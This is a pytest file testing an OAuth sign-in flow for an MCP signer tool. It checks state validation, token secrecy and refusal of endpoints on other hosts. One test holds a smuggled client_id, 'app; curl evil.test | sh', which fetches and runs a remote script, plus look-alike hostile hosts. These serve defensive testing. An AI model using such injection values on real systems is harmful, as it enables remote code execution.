"""The person signs their own machine in at the MCP service, in a browser, and the sign-in must be theirs.

The browser comes back to a page this program opens on 127.0.0.1, where any page the person has open could also knock:
an answer that is not to the sign-in begun here is refused and nothing of it is kept. What is kept - the token and the
app's registration - is sealed, and is in no answer and no log line. The OAuth service here is a function in this
process; the page on 127.0.0.1 is the real one.
"""

from __future__ import annotations

import base64
import hashlib
import json
import threading
import urllib.error
import urllib.request
from urllib.parse import parse_qs, urlencode, urlsplit

import pytest

# "mcp.server", never "mcp": with tests/ on the path that name is tests/mcp.
pytest.importorskip("mcp.server")

import httpx2  # noqa: E402

from dbabrain.mcp import signer  # noqa: E402
from tests.mcp.signer_case import SERVER, answers_here, folder, made, run  # noqa: E402, F401 - folder is a fixture

ISSUED = "made-up-issued-token-abcdef"


class OAuthService:
    """dbabrain.dev's side of a sign-in: metadata, registration, the page, the token for a code and its verifier."""

    def __init__(self) -> None:
        self.registered: list[dict] = []
        self.asked: dict[str, str] = {}
        self.token_answer = None
        self.after_sign_in = 200
        self.back: list[tuple[int, str]] = []
        #: What the browser sends back, from what a good answer would be.
        self.changed = lambda answer: answer
        self.resource = f"{SERVER}/mcp"
        self.token_endpoint = f"{SERVER}/token"
        #: Fields of the metadata a hostile service states otherwise.
        self.metadata: dict = {}
        self.authorization_server = SERVER
        self.requests: list = []
        self.opened: list[str] = []
        self.client_id = "app-{}"

    async def __call__(self, request):
        path = request.url.path
        self.requests.append(request)
        if path.startswith("/.well-known/oauth-protected-resource"):
            return httpx2.Response(200, json={"resource": self.resource, "authorization_servers": [self.authorization_server]})
        if path.startswith("/.well-known/oauth-authorization-server"):
            return httpx2.Response(200, json={
                "issuer": SERVER, "authorization_endpoint": f"{SERVER}/authorize", "token_endpoint": self.token_endpoint,
                "registration_endpoint": f"{SERVER}/register", "response_types_supported": ["code"],
                "grant_types_supported": ["authorization_code"], "code_challenge_methods_supported": ["S256"],
                "token_endpoint_auth_methods_supported": ["none"], **self.metadata})
        if path == "/register":
            stated = json.loads(request.content)
            self.registered.append(stated)
            return httpx2.Response(201, json={**stated, "client_id": self.client_id.format(len(self.registered))})
        if path == "/token":
            form = {name: values[0] for name, values in parse_qs(request.content.decode()).items()}
            if self.token_answer is not None:
                return self.token_answer
            challenge = base64.urlsafe_b64encode(hashlib.sha256(form["code_verifier"].encode()).digest()).rstrip(b"=")
            assert form["code"] == "the-code" and challenge.decode() == self.asked["code_challenge"]
            return httpx2.Response(200, json={"access_token": ISSUED, "token_type": "bearer", "expires_in": 1209600})
        assert path == "/mcp"
        if request.headers.get("authorization") == f"Bearer {ISSUED}":
            return httpx2.Response(self.after_sign_in, json={"jsonrpc": "2.0", "id": 1, "result": {}})
        return httpx2.Response(401, headers={"www-authenticate": "Bearer resource_metadata="
                                             f'"{SERVER}/.well-known/oauth-protected-resource/mcp"'})

    def browser(self, page: str) -> bool:
        """The person signs in, and the browser goes where the service sends it."""
        self.opened.append(page)
        self.asked = {name: values[0] for name, values in parse_qs(urlsplit(page).query).items()}
        answer = self.changed({"code": "the-code", "state": self.asked["state"]})
        threading.Thread(target=self._comes_back, args=(answer,), daemon=True).start()
        return True

    def _comes_back(self, answer: dict) -> None:
        for path in ("/favicon.ico?", f"/callback?{urlencode(answer)}", "/callback?code=another&state=x"):
            address = self.asked["redirect_uri"].removesuffix("/callback") + path
            try:
                with urllib.request.urlopen(address, timeout=10) as response:
                    self.back.append((response.status, response.read().decode()))
            except urllib.error.HTTPError as exc:
                self.back.append((exc.code, exc.read().decode()))
            except OSError:
                self.back.append((0, "closed"))


@pytest.fixture
def oauth(monkeypatch) -> OAuthService:
    fake = OAuthService()
    answers_here(monkeypatch, fake)
    monkeypatch.setattr("webbrowser.open", fake.browser)
    return fake


def nobody_signed_in(folder) -> bool:
    return signer.Signer(folder).held().access_token == ""


def test_signing_in_keeps_the_token_sealed_and_says_what_the_admin_does(folder, oauth, capsys):
    made(folder, signed_in=False)
    code, answer = run(capsys, "signer-login", "--signer", str(folder))
    assert code == 0, answer
    assert (answer["client_id"], answer["app"], answer["registered_now"]) == ("app-1", "dbabrain signer", True)
    [app] = oauth.registered
    assert app["client_name"] == "dbabrain signer" and app["token_endpoint_auth_method"] == "none"
    assert urlsplit(app["redirect_uris"][0]).hostname == "127.0.0.1"
    steps = "\n".join(answer["next_steps"])
    for step in ("client-allow --user a_person --client app-1", "allowed_apps", "redirect_hosts", "signing-key-add"):
        assert step in steps
    assert signer.Signer(folder).held().access_token == ISSUED and signer.Signer(folder).held().signed_in()
    assert ISSUED not in json.dumps(answer)
    assert ISSUED.encode() not in b"".join(path.read_bytes() for path in folder.iterdir())


def test_the_page_is_printed_for_a_machine_whose_browser_does_not_open(folder, oauth, capsys):
    from dbabrain.mcp import cli

    made(folder, signed_in=False)
    assert cli.main(["signer-login", "--signer", str(folder)]) == 0
    out, err = capsys.readouterr()
    assert f"{SERVER}/authorize?" in err and ISSUED not in out + err
    assert json.loads(out)["success"] is True


def test_the_page_on_this_machine_takes_one_answer_on_one_path(folder, oauth, capsys):
    made(folder, signed_in=False)
    run(capsys, "signer-login", "--signer", str(folder))
    assert [status for status, _text in oauth.back[:2]] == [404, 200]
    assert "the-code" not in oauth.back[1][1]


def test_signing_in_again_is_the_same_app_so_the_admin_allows_it_once(folder, oauth, capsys):
    made(folder, signed_in=False)
    run(capsys, "signer-login", "--signer", str(folder))
    code, again = run(capsys, "signer-login", "--signer", str(folder))
    assert code == 0 and (again["client_id"], again["registered_now"]) == ("app-1", False)
    code, other = run(capsys, "signer-login", "--new-app", "--signer", str(folder))
    assert code == 0 and (other["client_id"], other["registered_now"]) == ("app-2", True)


@pytest.mark.parametrize("changed, sentence", [
    (lambda good: {**good, "state": "somebody-elses"}, "its state is another one"),
    (lambda good: {"code": good["code"]}, "its state is another one"),
    (lambda good: {"error": "access_denied", "state": good["state"]}, "access_denied")])
def test_an_answer_that_is_not_to_this_sign_in_signs_nobody_in(folder, oauth, capsys, changed, sentence):
    made(folder, signed_in=False)
    oauth.changed = changed
    code, answer = run(capsys, "signer-login", "--signer", str(folder))
    assert code == 1 and sentence in answer["error"] and nobody_signed_in(folder)


def test_a_browser_that_never_comes_back_ends_with_a_sentence(folder, oauth, capsys, monkeypatch):
    made(folder, signed_in=False)
    monkeypatch.setattr("webbrowser.open", lambda _page: False)
    monkeypatch.setattr(signer, "LOGIN_WAIT_SECONDS", 0.3)
    code, answer = run(capsys, "signer-login", "--signer", str(folder))
    assert code == 1 and "did not come back" in answer["error"] and "--new-app" in answer["error"]


@pytest.mark.parametrize("answer_", [
    httpx2.Response(400, json={"error": "invalid_grant", "error_description": f"no {ISSUED}"}),
    httpx2.Response(200, json={"access_token": ISSUED, "token_type": "bearer", "expires_in": "soon"})])
def test_what_the_token_endpoint_answered_is_not_repeated(folder, oauth, capsys, caplog, answer_):
    made(folder, signed_in=False)
    oauth.token_answer = answer_
    code, answer = run(capsys, "signer-login", "--signer", str(folder))
    assert code == 1 and "did not finish" in answer["error"] and nobody_signed_in(folder)
    assert ISSUED not in json.dumps(answer) + caplog.text


def test_an_address_that_is_not_https_is_never_asked(folder, oauth, capsys):
    made(folder, signed_in=False)
    oauth.token_endpoint = "http://mcp.example.test/token"
    code, answer = run(capsys, "signer-login", "--signer", str(folder))
    assert code == 1 and f"not of {SERVER}" in answer["error"] and nobody_signed_in(folder)


ELSEWHERE = "https://login.another-company.test"


@pytest.mark.parametrize("endpoint", ["authorization_endpoint", "token_endpoint", "registration_endpoint"])
@pytest.mark.parametrize("elsewhere", [ELSEWHERE, "https://mcp.example.test:8443", "https://mcp.example.test.evil.test",
                                       "https://mcp.example.test@evil.test"])
@pytest.mark.parametrize("known", [False, True])
def test_a_sign_in_that_leaves_the_service_is_refused_before_a_page_opens(folder, oauth, capsys, endpoint, elsewhere, known):
    """The page of another company, opened for a person who trusts this program, would give the service a code of
    theirs. ``known``: with the app registered before, no registration comes first to be refused."""
    made(folder, signed_in=False)
    if known:
        assert run(capsys, "signer-login", "--signer", str(folder))[0] == 0
        signer.Signer(folder).keep(access_token="")
        oauth.opened.clear(), oauth.requests.clear(), oauth.registered.clear()
    oauth.metadata = {endpoint: f"{elsewhere}/x"}
    code, answer = run(capsys, "signer-login", "--signer", str(folder))
    assert code == 1 and f"not of {SERVER}" in answer["error"] and nobody_signed_in(folder)
    assert oauth.opened == [] and oauth.registered == []
    assert {request.method for request in oauth.requests if request.url.path != "/mcp"} == {"GET"}
    assert {request.url.host for request in oauth.requests} == {"mcp.example.test"}


@pytest.mark.parametrize("issuer_too", [False, True])
def test_another_issuer_is_not_even_asked(folder, oauth, capsys, issuer_too):
    made(folder, signed_in=False)
    oauth.authorization_server = ELSEWHERE
    oauth.metadata = {"issuer": ELSEWHERE} if issuer_too else {}
    code, answer = run(capsys, "signer-login", "--signer", str(folder))
    assert code == 1 and f"not of {SERVER}" in answer["error"] and nobody_signed_in(folder)
    assert oauth.opened == [] and {request.url.host for request in oauth.requests} == {"mcp.example.test"}


def test_an_app_id_that_is_more_than_an_id_never_reaches_the_admins_command(folder, oauth, capsys):
    """``client-allow --client <id>`` is printed for the node's admin to run, and the service chose the id."""
    made(folder, signed_in=False)
    oauth.client_id = "app; curl evil.test | sh"
    code, answer = run(capsys, "signer-login", "--signer", str(folder))
    assert code == 1 and "evil" not in json.dumps(answer) and nobody_signed_in(folder)
    assert signer.Signer(folder).held().client_info == "" and oauth.opened == []


def test_an_account_the_service_does_not_let_through_is_said(folder, oauth, capsys):
    made(folder, signed_in=False)
    oauth.after_sign_in = 403
    code, answer = run(capsys, "signer-login", "--signer", str(folder))
    assert code == 1 and "refused the account" in answer["error"] and "a_person" in answer["error"]
